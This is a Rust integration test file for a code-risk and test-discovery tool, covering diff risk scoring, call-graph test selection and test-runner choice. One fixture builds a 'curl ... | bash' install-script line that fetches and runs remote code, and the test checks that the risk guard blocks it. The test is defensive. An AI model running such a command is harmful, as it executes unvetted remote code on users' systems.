#![allow(clippy::expect_used, clippy::unwrap_used, clippy::panic)]
//! Slice 1 integration tests: antibody/blast escalation, 2-hop call-graph `verify`,
//! generic symbol filtering, import-less pytest, JS/TS offline runners, and in-crate `--lib`.

use std::fs;
use std::io::Write;
use std::path::Path;
use std::process::{Command, Stdio};

use engram::store::cache::{CacheOpenResult, CachedFileRow, CachedSymbolRow, WorktreeCache};
use engram::store::{
    RegisteredRootEntry, RootRegistryFile, build_project_paths, compute_project_key,
    compute_root_id, ensure_private_dir, path_fs_identity, save_root_registry,
};
use serde_json::Value;
use tempfile::TempDir;

fn myelum_bin() -> &'static str {
    env!("CARGO_BIN_EXE_myelum")
}

fn init_git(dir: &Path) {
    let st = Command::new("git")
        .current_dir(dir)
        .args(["init", "-q"])
        .env_remove("GIT_DIR")
        .env_remove("GIT_WORK_TREE")
        .env_remove("GIT_INDEX_FILE")
        .status()
        .expect("git init");
    assert!(st.success());
}

fn register_and_open_cache(data_dir: &Path, repo: &Path) -> WorktreeCache {
    ensure_private_dir(data_dir).expect("data_dir");
    let canon = repo.canonicalize().expect("canon");
    let project_key = compute_project_key(None, &canon);
    let root_id = compute_root_id(&canon);
    let fs_identity = path_fs_identity(&canon).expect("fs_identity");
    let paths = build_project_paths(
        data_dir.to_path_buf(),
        project_key.clone(),
        root_id.clone(),
        canon.clone(),
    );
    ensure_private_dir(&paths.worktree_cache_dir).expect("cache dir");
    let mut reg = RootRegistryFile::default();
    reg.roots.insert(
        canon.to_string_lossy().into_owned(),
        RegisteredRootEntry {
            project_key: project_key.clone(),
            root_id: root_id.clone(),
            fs_identity,
        },
    );
    save_root_registry(data_dir, &reg).expect("save registry");
    match WorktreeCache::open_or_rebuild_quiesced(&paths.cache_db, &project_key, &root_id)
        .expect("open cache")
    {
        CacheOpenResult::Ready(c) => c,
        _ => panic!("expected Ready cache"),
    }
}

fn publish_file(
    cache: &mut WorktreeCache,
    path_key: &str,
    blob_id: &str,
    ino: usize,
    rows: Vec<CachedSymbolRow>,
) {
    let file = CachedFileRow {
        path_key: path_key.to_owned(),
        display_path: path_key.to_owned(),
        handle_identity: format!("unix:1:{ino}"),
        size: 64,
        mtime_ns: 1_700_000_000_000_000_000,
        index_oid: None,
        blob_id: blob_id.to_owned(),
        parser_version: 4,
        state: "ok".to_owned(),
        file_gen: 0,
        indexed_at: 1_700_000_001,
        payload_bytes: 64,
    };
    cache.publish_file_symbols(None, &file, &rows).expect("pub");
}

fn sym_row(
    path: &str,
    blob: &str,
    is_call: bool,
    name: &str,
    enclosing: Option<&str>,
    line: u32,
) -> CachedSymbolRow {
    CachedSymbolRow {
        rowid: 0,
        path_key: path.to_owned(),
        blob_id: blob.to_owned(),
        parser_version: 4,
        kind: if is_call { "call" } else { "function" }.to_owned(),
        is_call,
        name: name.to_owned(),
        enclosing_symbol: enclosing.map(str::to_owned),
        signature: if is_call {
            String::new()
        } else {
            format!("fn {name}()")
        },
        first_line: line,
        last_line: line + 1,
        ordinal: line,
        span_hash: None,
    }
}

fn run_verify_json(repo: &Path, data_dir: &Path, files: &[&str]) -> Value {
    let mut cmd = Command::new(myelum_bin());
    cmd.current_dir(repo)
        .env("ENGRAM_DATA_DIR", data_dir)
        .env("DECIDE_OFFLINE", "1")
        .env("MYELUM_ACCELERATE", "0")
        .args(["verify", "--json"]);
    for f in files {
        cmd.args(["--file", f]);
    }
    let out = cmd.output().expect("run verify");
    assert!(
        out.status.success(),
        "verify failed: stderr={}",
        String::from_utf8_lossy(&out.stderr)
    );
    serde_json::from_slice(&out.stdout).expect("valid verify json")
}

fn run_guard_risk(args: &[&str], data_dir: &Path, diff: &[u8]) -> (Option<i32>, Value) {
    let mut child = Command::new(myelum_bin())
        .args(args)
        .env("ENGRAM_DATA_DIR", data_dir)
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("spawn guard risk");
    child.stdin.take().unwrap().write_all(diff).unwrap();
    let out = child.wait_with_output().expect("wait guard risk");
    (
        out.status.code(),
        serde_json::from_slice(&out.stdout).expect("risk json"),
    )
}

#[test]
fn guard_risk_fail_on_high_blocks_antibody_and_escalates_high_blast_untested() {
    let tmp = TempDir::new().expect("tmp");
    let data_dir = tmp.path().join("data");
    let repo = tmp.path().join("repo");
    fs::create_dir_all(repo.join("src")).expect("mkdir");
    init_git(&repo);

    let pipe_line = ["curl", " -fsSL https://example.com/a ", "| ", "bash"].concat();
    let ab_diff = format!(
        "diff --git a/scripts/install.sh b/scripts/install.sh\n--- a/scripts/install.sh\n+++ b/scripts/install.sh\n@@ -1,1 +1,2 @@\n+{pipe_line}\n"
    );
    let (code, ab_json) = run_guard_risk(
        &[
            "guard",
            "risk",
            "--stdin",
            "--json",
            "--warn-threshold=1.0",
            "--fail-on-high",
        ],
        &data_dir,
        ab_diff.as_bytes(),
    );
    assert_eq!(code, Some(1), "blocking antibody must exit 1");
    assert_ne!(ab_json["band"], "high");
    assert_eq!(ab_json["effective_band"], "high");

    let mut cache = register_and_open_cache(&data_dir, &repo);
    publish_file(
        &mut cache,
        "src/hot.rs",
        "b_hot",
        10,
        vec![sym_row(
            "src/hot.rs",
            "b_hot",
            false,
            "hot_dispatch",
            None,
            1,
        )],
    );
    for i in 0..8usize {
        let p = format!("src/caller_{i}.rs");
        let b = format!("b_{i}");
        publish_file(
            &mut cache,
            &p,
            &b,
            20 + i,
            vec![sym_row(&p, &b, true, "hot_dispatch", Some("handle"), 3)],
        );
    }
    drop(cache);

    let hot_diff = b"diff --git a/src/hot.rs b/src/hot.rs\n--- a/src/hot.rs\n+++ b/src/hot.rs\n@@ -1,1 +1,2 @@\n+pub fn hot_dispatch() { let _ = 1; }\n";
    let (code2, blast_json) = run_guard_risk(
        &[
            "guard",
            "risk",
            "--stdin",
            "--json",
            "--root",
            repo.to_str().unwrap(),
            "--warn-threshold=1.0",
        ],
        &data_dir,
        hot_diff,
    );
    assert_eq!(code2, Some(0));
    assert_eq!(blast_json["effective_band"], "uncertain");
    assert_eq!(blast_json["needs_attention"], Value::Bool(true));
    assert!(
        blast_json["factors"]
            .as_array()
            .unwrap()
            .iter()
            .any(|f| f["id"] == "high_blast_untested"),
        "expected high_blast_untested factor: {blast_json}"
    );
}

fn seed_two_hop_cache(data_dir: &Path, repo: &Path) {
    let mut cache = register_and_open_cache(data_dir, repo);
    let entries = [
        (
            "src/core_mod.rs",
            "b1",
            1,
            vec![sym_row("src/core_mod.rs", "b1", false, "core_fn", None, 1)],
        ),
        (
            "src/service.rs",
            "b2",
            2,
            vec![
                sym_row("src/service.rs", "b2", false, "service_fn", None, 1),
                sym_row(
                    "src/service.rs",
                    "b2",
                    true,
                    "core_fn",
                    Some("Service::service_fn"),
                    2,
                ),
            ],
        ),
        (
            "tests/service_test.rs",
            "b3",
            3,
            vec![sym_row(
                "tests/service_test.rs",
                "b3",
                true,
                "service_fn",
                Some("checks_service"),
                2,
            )],
        ),
        (
            "src/core_py.py",
            "b4",
            4,
            vec![sym_row("src/core_py.py", "b4", false, "core_py", None, 1)],
        ),
        (
            "src/service_py.py",
            "b5",
            5,
            vec![
                sym_row("src/service_py.py", "b5", false, "service_py", None, 2),
                sym_row(
                    "src/service_py.py",
                    "b5",
                    true,
                    "core_py",
                    Some("service_py"),
                    3,
                ),
            ],
        ),
        (
            "tests/test_service.py",
            "b6",
            6,
            vec![sym_row(
                "tests/test_service.py",
                "b6",
                true,
                "service_py",
                Some("test_svc"),
                3,
            )],
        ),
    ];
    for (p, b, ino, rows) in entries {
        publish_file(&mut cache, p, b, ino, rows);
    }
}

#[test]
fn verify_discovers_two_hop_rust_and_python_call_graph_tests_via_cache() {
    let tmp = TempDir::new().expect("tmp");
    let data_dir = tmp.path().join("data");
    let repo = tmp.path().join("repo");
    fs::create_dir_all(repo.join("src")).expect("src");
    fs::create_dir_all(repo.join("tests")).expect("tests");
    init_git(&repo);

    for (path, body) in [
        ("Cargo.toml", "[package]\nname='demo'\nversion='0.1.0'\n"),
        ("src/lib.rs", "pub mod core_mod;\npub mod service;\n"),
        ("src/core_mod.rs", "pub fn core_fn() -> i32 { 7 }\n"),
        (
            "src/service.rs",
            "pub fn service_fn() -> i32 { crate::core_mod::core_fn() }\n",
        ),
        (
            "tests/service_test.rs",
            "#[test]\nfn checks_service() { assert_eq!(demo::service::service_fn(), 7); }\n",
        ),
        ("src/core_py.py", "def core_py():\n    return 7\n"),
        (
            "src/service_py.py",
            "from core_py import core_py\ndef service_py():\n    return core_py()\n",
        ),
        (
            "tests/test_service.py",
            "from service_py import service_py\ndef test_svc():\n    assert service_py() == 7\n",
        ),
    ] {
        fs::write(repo.join(path), body).expect("write");
    }

    seed_two_hop_cache(&data_dir, &repo);
    let rs_plan = run_verify_json(&repo, &data_dir, &["src/core_mod.rs"]);
    assert_eq!(rs_plan["plan"]["uncovered"], 0, "rs_plan={rs_plan}");
    assert!(
        rs_plan["plan"]["commands"]
            .to_string()
            .contains("service_test"),
        "expected 2-hop service_test in {rs_plan}"
    );

    let py_plan = run_verify_json(&repo, &data_dir, &["src/core_py.py"]);
    assert_eq!(py_plan["plan"]["uncovered"], 0, "py_plan={py_plan}");
    let py_cmds = py_plan["plan"]["commands"].to_string();
    assert!(
        py_cmds.contains("pytest") && py_cmds.contains("tests/test_service.py"),
        "expected 2-hop pytest in {py_plan}"
    );
}

#[test]
fn verify_supports_importless_pytest_bun_vitest_generic_filter_and_incrate_lib() {
    let tmp = TempDir::new().expect("tmp");
    let data_dir = tmp.path().join("data");
    let repo = tmp.path().join("repo");
    fs::create_dir_all(repo.join("tests")).expect("tests");
    fs::create_dir_all(repo.join("crates/demo/src")).expect("crate src");
    fs::create_dir_all(repo.join("web/node_modules/.bin")).expect("vitest dir");
    init_git(&repo);

    for (path, body) in [
        ("parser.py", "def parse_packet():\n    return 1\n"),
        (
            "tests/test_parse.py",
            "def test_parse():\n    assert parse_packet() == 1\n",
        ),
        (
            "generic.py",
            "def read():\n    return 1\ndef open():\n    return 2\n",
        ),
        (
            "tests/test_unrelated.py",
            "def test_other():\n    return read() + open()\n",
        ),
        ("bun.lock", ""),
        ("widget.test.ts", "test('works', () => {});\n"),
        ("web/node_modules/.bin/vitest", "#!/bin/sh\n"),
        ("web/card.test.tsx", "it('renders', () => {});\n"),
        (
            "crates/demo/Cargo.toml",
            "[package]\nname='demo'\nversion='0.1.0'\n",
        ),
        ("crates/demo/src/lib.rs", "pub mod engine;\n"),
        ("crates/demo/src/engine.rs", "pub fn step() -> i32 { 1 }\n"),
        (
            "crates/demo/src/tests.rs",
            "#[test]\nfn engine_ok() { assert_eq!(1, 1); }\n",
        ),
    ] {
        fs::write(repo.join(path), body).expect("write");
    }

    let py = run_verify_json(&repo, &data_dir, &["parser.py"]);
    assert_eq!(py["plan"]["uncovered"], 0, "py={py}");
    assert_eq!(
        py["plan"]["commands"][0],
        serde_json::json!(["python3", "-B", "-m", "pytest", "-q", "tests/test_parse.py"])
    );

    let generic = run_verify_json(&repo, &data_dir, &["generic.py"]);
    assert_eq!(generic["plan"]["uncovered"], 1, "generic={generic}");
    assert_eq!(generic["plan"]["matches"], 0, "generic={generic}");

    let bun = run_verify_json(&repo, &data_dir, &["widget.test.ts"]);
    assert_eq!(bun["plan"]["uncovered"], 0, "bun={bun}");
    assert_eq!(
        bun["plan"]["commands"][0],
        serde_json::json!(["bun", "test", "widget.test.ts"])
    );

    // Without root bun.lock, nested web/card.test.tsx falls back to confined vitest.
    fs::remove_file(repo.join("bun.lock")).expect("rm bun.lock");
    let vitest = run_verify_json(&repo, &data_dir, &["web/card.test.tsx"]);
    assert_eq!(vitest["plan"]["uncovered"], 0, "vitest={vitest}");
    assert_eq!(
        vitest["plan"]["commands"][0],
        serde_json::json!(["./web/node_modules/.bin/vitest", "run", "web/card.test.tsx"])
    );

    let rs = run_verify_json(&repo, &data_dir, &["crates/demo/src/engine.rs"]);
    assert_eq!(rs["plan"]["uncovered"], 0, "rs={rs}");
    assert!(
        rs["plan"]["commands"].to_string().contains("--lib"),
        "expected --lib in {rs}"
    );
}
